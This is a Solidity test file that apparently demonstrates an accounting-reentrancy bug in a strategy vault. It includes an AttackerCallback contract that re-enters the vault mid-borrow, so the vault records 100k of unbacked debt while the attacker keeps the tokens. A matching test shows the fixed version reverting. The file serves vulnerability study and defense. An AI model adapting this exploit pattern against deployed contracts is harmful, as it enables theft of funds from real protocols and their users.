// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {MiniTest} from "./utils/MiniTest.sol";
import {MockToken} from "../src/MockToken.sol";
import {IPositionProtocol, StrategyVaultAccounting} from "../src/Case02_AccountingReentrancyZeroDelta.sol";

contract ReentrantLendingPool is IPositionProtocol {
    MockToken public immutable asset;
    mapping(address => uint256) public override debtOf;

    constructor(MockToken _asset) {
        asset = _asset;
    }

    function borrow(uint256 amount, address callbackTarget, bytes calldata callbackData) external override {
        // Debt increases on lending pool, while borrowed funds are diverted via attacker callback
        debtOf[msg.sender] += amount;
        asset.mint(callbackTarget, amount);

        if (callbackData.length > 0) {
            (bool ok,) = callbackTarget.call(callbackData);
            require(ok, "callback failed");
        }
    }
}

contract AttackerCallback {
    StrategyVaultAccounting public immutable vault;
    bool public useFixedAccounting;

    constructor(StrategyVaultAccounting _vault, bool _useFixed) {
        vault = _vault;
        useFixedAccounting = _useFixed;
    }

    function onBorrow() external {
        // Reenter accounting after debt mutated, resetting `recordedDebt` to post-borrow debt
        // so outer `managePosition` computes delta == 0 and skips `UnbackedDebtIncrease()`.
        if (useFixedAccounting) {
            vault.accountPositionFixed();
        } else {
            vault.accountPositionVulnerable();
        }
    }
}

contract Case02_AccountingReentrancyZeroDeltaTest is MiniTest {
    MockToken asset;
    ReentrantLendingPool pool;
    StrategyVaultAccounting vault;
    address operator = address(0x0A02);

    function setUp() public {
        asset = new MockToken("USD Coin", "USDC");
        pool = new ReentrantLendingPool(asset);
        vault = new StrategyVaultAccounting(asset, pool, operator);
    }

    function test_Exploit_ReenteringAccountingAllowsUnbackedDebt() public {
        AttackerCallback attacker = new AttackerCallback(vault, false);
        bytes memory cb = abi.encodeCall(AttackerCallback.onBorrow, ());

        vm.prank(operator);
        // Vault assumes 100k borrowed against >=99k received; instead receives 0 tokens while debt jumps 100k
        vault.manageBorrowVulnerable(100_000e6, address(attacker), cb);

        assertEq(pool.debtOf(address(vault)), 100_000e6, "vault accrued 100k debt");
        assertEq(asset.balanceOf(address(vault)), 0, "vault received 0 tokens");
        assertEq(asset.balanceOf(address(attacker)), 100_000e6, "attacker diverted 100k");
    }

    function test_Fix_GuardPreventsReenteringAccountingAndBlocksUnbackedDebt() public {
        AttackerCallback attacker = new AttackerCallback(vault, true);
        bytes memory cb = abi.encodeCall(AttackerCallback.onBorrow, ());

        vm.prank(operator);
        vm.expectRevert(); // callback fails on Reentrant() OR UnbackedDebtIncrease() reverts
        vault.manageBorrowFixed(100_000e6, address(attacker), cb);
    }
}
